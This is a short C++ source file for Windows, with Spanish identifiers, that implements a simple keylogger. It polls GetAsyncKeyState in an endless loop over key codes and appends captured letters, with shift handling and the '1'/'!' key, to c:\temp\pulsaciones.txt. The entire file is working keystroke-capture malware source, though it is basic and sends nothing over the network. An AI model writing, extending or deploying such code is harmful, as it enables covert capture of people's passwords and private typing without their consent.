#include <iostream>
#include <Windows.h>
#include <WinUser.h>
#include <fstream>
#pragma comment(lib, "User32.lib")

using namespace std;

void registrar();

int main()
{
    registrar();
    return 0;
}

void registrar()
{
    char tecla;

    for(;;)
    {
        for(tecla=8; tecla<=222; tecla++)
        {
            if(GetAsyncKeyState(tecla) == -32767)
            {
                ofstream saveKey("c:\\temp\\pulsaciones.txt", ios::app);

                if( (tecla>64)&&(tecla<91) && !(GetAsyncKeyState(0x10)))
                {
                    tecla+=32;
                    saveKey << tecla;
                    saveKey.close();
                    break;
                }else if( (tecla>64)&&(tecla<91) )
                {
                    saveKey << tecla;
                    saveKey.close();
                    break;
                }else
                {
                    switch (tecla)
                    {
                    case 49:
                    {
                        if(GetAsyncKeyState(0x10))
                            saveKey << "!";
                        else
                            saveKey << "1";
                    }
                    break;
                    }
                }
                
            }
        }
    }
}